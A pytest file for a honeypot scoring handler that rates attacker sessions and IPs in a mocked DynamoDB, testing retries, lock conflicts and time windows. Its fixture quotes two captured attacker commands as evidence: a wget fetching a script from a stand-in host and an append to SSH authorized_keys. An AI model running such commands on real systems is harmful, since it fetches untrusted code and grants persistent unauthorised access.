"""Tests for hp-scorer's handler, against fake DynamoDB (moto)."""

from __future__ import annotations

import sys
from datetime import UTC, datetime
from pathlib import Path

import boto3
import pytest
from moto import mock_aws

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

import handler

NOW = datetime(2026, 12, 4, 12, 0, tzinfo=UTC)
IP = "203.0.113.45"
SESSION = "euw1-3f9a1c2b7d4e"
TECHNIQUES = [
    {
        "id": "T1105",
        "name": "Ingress Tool Transfer",
        "tactic": "command-and-control",
        "evidence": "wget http://198.51.100.7/x.sh",
    },
    {
        "id": "T1098.004",
        "name": "Account Manipulation: SSH Authorized Keys",
        "tactic": "persistence",
        "evidence": "echo k >> ~/.ssh/authorized_keys",
    },
]
RULES = {
    "techniques": TECHNIQUES,
    "technique_points": 20,
    "commands_total": 3,
    "commands_matched": 2,
    "unmatched_count": 1,
}
REPUTATION = {
    "abuse_confidence": 100,
    "status": "ok",
    "source": "blacklist",
    "checked_at": "2026-12-04T11:59:00.000000Z",
}


@pytest.fixture
def db(monkeypatch):
    monkeypatch.setenv("AWS_DEFAULT_REGION", "us-east-1")
    with mock_aws():
        handler._dynamodb = None
        resource = boto3.resource("dynamodb")
        # Keys and indexes as in infra/live/hub/tables.
        resource.create_table(
            TableName="hp-sessions",
            BillingMode="PAY_PER_REQUEST",
            KeySchema=[{"AttributeName": "session_id", "KeyType": "HASH"}],
            AttributeDefinitions=[
                {"AttributeName": "session_id", "AttributeType": "S"},
                {"AttributeName": "src_ip", "AttributeType": "S"},
                {"AttributeName": "start_ts", "AttributeType": "S"},
            ],
            GlobalSecondaryIndexes=[
                {
                    "IndexName": "by-ip",
                    "KeySchema": [
                        {"AttributeName": "src_ip", "KeyType": "HASH"},
                        {"AttributeName": "start_ts", "KeyType": "RANGE"},
                    ],
                    "Projection": {
                        "ProjectionType": "INCLUDE",
                        "NonKeyAttributes": ["sensor", "gated", "verified", "analysis"],
                    },
                }
            ],
        )
        resource.create_table(
            TableName="hp-attackers",
            BillingMode="PAY_PER_REQUEST",
            KeySchema=[{"AttributeName": "ip", "KeyType": "HASH"}],
            AttributeDefinitions=[{"AttributeName": "ip", "AttributeType": "S"}],
        )
        yield resource
        handler._dynamodb = None


def _session(
    db,
    session_id=SESSION,
    sensor="euw1",
    start="2026-12-04T11:00:00.000000Z",
    ip=IP,
    **extra,
):
    item = {
        "session_id": session_id,
        "sensor": sensor,
        "src_ip": ip,
        "start_ts": start,
        "end_ts": start.replace("11:00:00", "11:02:00"),
        "login_success": True,
        "downloads_count": 1,
        "uploads_count": 0,
        "gated": True,
        "verified": True,
        "geo": {"country": "NL"},
        "schema_version": 1,
    }
    item.update(extra)
    db.Table("hp-sessions").put_item(Item=item)


def _run(**overrides):
    event = {
        "session_id": SESSION,
        "src_ip": IP,
        "sensor": "euw1",
        "rules": RULES,
        "reputation": REPUTATION,
    }
    event.update(overrides)
    return handler.handler(event, None, now=NOW)


def test_scores_and_saves_the_proposal_example(db):
    _session(db)
    out = _run()

    assert out["session_score"] == 55 and out["attacker_score"] == 85
    assert out["verified"] is True and out["technique_ids"] == ["T1105", "T1098.004"]
    assert out["abuse_confidence"] == 100 and out["reputation_status"] == "ok"

    analysis = db.Table("hp-sessions").get_item(Key={"session_id": SESSION})["Item"][
        "analysis"
    ]
    assert analysis["session_score"] == 55
    assert analysis["score_breakdown"] == {"login": 15, "techniques": 20, "malware": 20}
    assert (
        analysis["techniques"] == TECHNIQUES and analysis["reputation_status"] == "ok"
    )
    assert analysis["analysed_at"] == "2026-12-04T12:00:00.000000Z"

    attacker = db.Table("hp-attackers").get_item(Key={"ip": IP})["Item"]
    assert attacker["kind"] == "attacker" and attacker["attacker_score"] == 85
    assert attacker["score_breakdown"] == {
        "worst_session": 55,
        "reputation": 30,
        "multi_sensor": 0,
    }
    assert attacker["worst_session_id"] == SESSION and attacker["sensors_seen"] == [
        "euw1"
    ]
    assert (
        attacker["country"] == "NL"
        and attacker["reputation"]["abuse_confidence"] == 100
    )
    assert attacker["schema_version"] == 1
    assert "block_status" not in attacker  # the decide step's job


def test_a_retry_gives_the_same_result(db):
    _session(db)
    first = _run()
    attacker_before = db.Table("hp-attackers").get_item(Key={"ip": IP})["Item"]
    second = _run()
    assert first == second
    after = db.Table("hp-attackers").get_item(Key={"ip": IP})["Item"]
    # Same content; only the lock's version moved on.
    assert after.pop("version") == attacker_before.pop("version") + 1
    assert after == attacker_before


def test_earlier_sessions_on_other_sensors_raise_the_attacker_score(db):
    _session(
        db,
        "use1-000000000001",
        "use1",
        "2026-12-03T11:00:00.000000Z",
        analysis={"session_score": 60},
    )
    _session(db, "aps1-000000000002", "aps1", "2026-12-02T11:00:00.000000Z")
    _session(
        db,
        "use1-000000000003",
        "use1",
        "2026-11-01T11:00:00.000000Z",
        analysis={"session_score": 60},
    )  # too old
    _session(
        db,
        "euw1-000000000004",
        "euw1",
        "2026-12-04T10:00:00.000000Z",
        ip="198.51.100.9",
    )  # another IP
    _session(db, login_success=False, downloads_count=0)
    out = _run(
        rules={"techniques": [], "technique_points": 0},
        reputation={"status": "unknown"},
    )

    assert out["session_score"] == 0
    assert out["attacker_breakdown"] == {
        "worst_session": 60,
        "reputation": 0,
        "multi_sensor": 10,
    }
    assert (
        out["attacker_score"] == 70 and out["worst_session_id"] == "use1-000000000001"
    )
    attacker = db.Table("hp-attackers").get_item(Key={"ip": IP})["Item"]
    assert (
        attacker["sessions_count"] == 3
        and attacker["first_seen"] == "2026-12-02T11:00:00.000000Z"
    )
    assert attacker["reputation"] == {"status": "unknown"}


def test_missing_reputation_counts_as_unknown(db):
    _session(db)
    out = _run(reputation=None)
    assert (
        out["reputation_status"] == "unknown"
        and out["attacker_breakdown"]["reputation"] == 0
    )
    assert "reputation" not in db.Table("hp-attackers").get_item(Key={"ip": IP})["Item"]


def test_hostile_technique_fields_are_cleaned(db):
    _session(db)
    rules = {
        "techniques": [
            {"id": "T1105", "name": "x" * 1000, "evidence": "e" * 1000},
            "junk",
            {"name": "no id"},
            {"id": 5},
        ],
        "technique_points": 10,
    }
    _run(rules=rules)
    techniques = db.Table("hp-sessions").get_item(Key={"session_id": SESSION})["Item"][
        "analysis"
    ]["techniques"]
    assert len(techniques) == 1
    assert (
        len(techniques[0]["name"]) == 128
        and len(techniques[0]["evidence"]) == 256
        and techniques[0]["tactic"] == ""
    )


def test_missing_session_raises_so_step_functions_retries(db):
    with pytest.raises(handler.SessionNotFound):
        _run()
    assert db.Table("hp-attackers").scan()["Count"] == 0


@pytest.mark.parametrize(
    "overrides",
    [
        {"session_id": "bad"},
        {"session_id": "euw1-xyz"},
        {"src_ip": "not-an-ip"},
        {"src_ip": None},
    ],
)
def test_invalid_input_is_refused(db, overrides):
    with pytest.raises(ValueError):
        _run(**overrides)


# --- Concurrency (review of #28) ----------------------------------------------


def test_a_session_scored_without_seeing_the_other_keeps_the_higher_score(
    db, monkeypatch
):
    """A (55) and B (15) from one IP, scored together: B's history doesn't
    show A yet (eventually consistent index), but the item does."""
    _session(db)  # A
    _session(db, "euw1-00000000000b", login_success=False, downloads_count=0)
    _run()  # A: attacker 85
    monkeypatch.setattr(handler, "_history", lambda ip, now: [])
    out = _run(
        session_id="euw1-00000000000b", rules={"techniques": [], "technique_points": 15}
    )
    assert out["session_score"] == 15
    assert out["attacker_score"] == 85 and out["worst_session_id"] == SESSION
    attacker = db.Table("hp-attackers").get_item(Key={"ip": IP})["Item"]
    assert attacker["attacker_score"] == 85 and attacker["worst_session_score"] == 55
    assert attacker["version"] == 2


def test_a_write_between_read_and_save_is_retried_with_the_new_data(db, monkeypatch):
    _session(db, login_success=False, downloads_count=0)
    # The other run's session: the parser wrote it 60-90 s before either run.
    _session(db, "use1-000000000099", "use1", "2026-12-04T09:00:00.000000Z")
    real_read = handler._read_attacker
    calls = []

    def read_then_someone_else_writes(table, ip):
        item = real_read(table, ip)
        if not calls:  # the first time only: another run saves in between
            table.put_item(
                Item={
                    "ip": ip,
                    "kind": "attacker",
                    "worst_session_id": "use1-000000000099",
                    "worst_session_score": 60,
                    "worst_session_start_ts": "2026-12-04T09:00:00.000000Z",
                    "sensors_seen": ["use1"],
                    "sessions_count": 1,
                    "last_seen": "2026-12-04T09:01:00.000000Z",
                    "scored_at": "2026-12-04T11:59:59.000000Z",  # just now
                    "version": 7,
                }
            )
        calls.append(item)
        return item

    monkeypatch.setattr(handler, "_read_attacker", read_then_someone_else_writes)
    out = _run(rules={"techniques": [], "technique_points": 0}, reputation=None)

    assert len(calls) == 2  # read, conflict, read again, saved
    assert out["attacker_score"] == 60 + 0 + 5  # their worst session; use1 + euw1
    attacker = db.Table("hp-attackers").get_item(Key={"ip": IP})["Item"]
    assert (
        attacker["version"] == 8 and attacker["worst_session_id"] == "use1-000000000099"
    )


def test_endless_conflicts_end_in_an_error_step_functions_retries(db, monkeypatch):
    _session(db)
    real_read = handler._read_attacker

    def always_changed(table, ip):
        item = real_read(table, ip)
        table.update_item(
            Key={"ip": ip},
            UpdateExpression="SET version = if_not_exists(version, :zero) + :one",
            ExpressionAttributeValues={":zero": 0, ":one": 1},
        )
        return item

    monkeypatch.setattr(handler, "_read_attacker", always_changed)
    with pytest.raises(handler.ConcurrentUpdate):
        _run()


def test_history_cap_keeps_the_newest_sessions(db, monkeypatch):
    monkeypatch.setattr(handler, "MAX_HISTORY", 2)
    _session(
        db,
        "use1-000000000001",
        "use1",
        "2026-12-01T11:00:00.000000Z",
        analysis={"session_score": 60},
    )  # oldest
    _session(
        db,
        "use1-000000000002",
        "use1",
        "2026-12-03T11:00:00.000000Z",
        analysis={"session_score": 20},
    )
    _session(db, login_success=False, downloads_count=0)  # newest: 2026-12-04
    out = _run(rules={"techniques": [], "technique_points": 0})
    assert out["worst_session_id"] == "use1-000000000002"  # the oldest one fell off


def test_old_sensors_drop_out_for_an_ip_that_returns_weekly(db):
    """Review of #28, Ahmad's case. Day 0: the IP hits all 3 sensors. Days 6
    and 12: only use1. On day 12 the plan's 7-day rule gives 0 multi-sensor
    points and 2 sessions (days 6 and 12), not 10 points and 4 sessions."""
    from datetime import timedelta

    day0 = NOW - timedelta(days=12)

    def at(day, sensor, n):
        when = day0 + timedelta(days=day)
        session_id = f"{sensor}-{n:012x}"
        start = when.strftime("%Y-%m-%dT%H:%M:%S.000000Z")
        _session(db, session_id, sensor, start, login_success=False, downloads_count=0)
        event = {
            "session_id": session_id,
            "src_ip": IP,
            "rules": {"techniques": [], "technique_points": 0},
        }
        return handler.handler(event, None, now=when + timedelta(minutes=5))

    at(0, "use1", 1)
    at(0, "euw1", 2)
    day0_out = at(0, "aps1", 3)
    assert day0_out["attacker_breakdown"]["multi_sensor"] == 10
    at(6, "use1", 4)
    out = at(12, "use1", 5)

    assert out["sensors_seen"] == ["use1"]
    assert out["attacker_breakdown"]["multi_sensor"] == 0
    attacker = db.Table("hp-attackers").get_item(Key={"ip": IP})["Item"]
    assert attacker["sessions_count"] == 2 and attacker["sensors_seen"] == ["use1"]


def test_old_sensors_drop_out_for_an_ip_scored_every_few_minutes(db):
    """Review of #28: every run writes scored_at, so for an IP scored at least
    every 10 minutes a "fresh" stored item always existed, and its sensor
    list was carried forward for good. Here: all 3 sensors at T0, then use1
    9 minutes apart either side of T0 + 7 days."""
    from datetime import timedelta

    t0 = NOW - timedelta(days=8)

    def at(when, sensor, n):
        session_id = f"{sensor}-{n:012x}"
        start = when.strftime("%Y-%m-%dT%H:%M:%S.000000Z")
        _session(db, session_id, sensor, start, login_success=False, downloads_count=0)
        event = {
            "session_id": session_id,
            "src_ip": IP,
            "rules": {"techniques": [], "technique_points": 0},
        }
        return handler.handler(event, None, now=when + timedelta(minutes=5))

    at(t0, "use1", 1)
    at(t0, "euw1", 2)
    at(t0, "aps1", 3)
    # Scored at T0 + 7 days - 5 min: the T0 sessions are still in the window.
    before = at(t0 + timedelta(days=7, minutes=-10), "use1", 4)
    assert before["attacker_breakdown"]["multi_sensor"] == 10
    # Scored 9 minutes later: the T0 sessions are now older than 7 days.
    out = at(t0 + timedelta(days=7, minutes=-1), "use1", 5)

    assert out["sensors_seen"] == ["use1"]
    assert out["attacker_breakdown"]["multi_sensor"] == 0
    attacker = db.Table("hp-attackers").get_item(Key={"ip": IP})["Item"]
    assert attacker["sessions_count"] == 2 and attacker["sensors_seen"] == ["use1"]
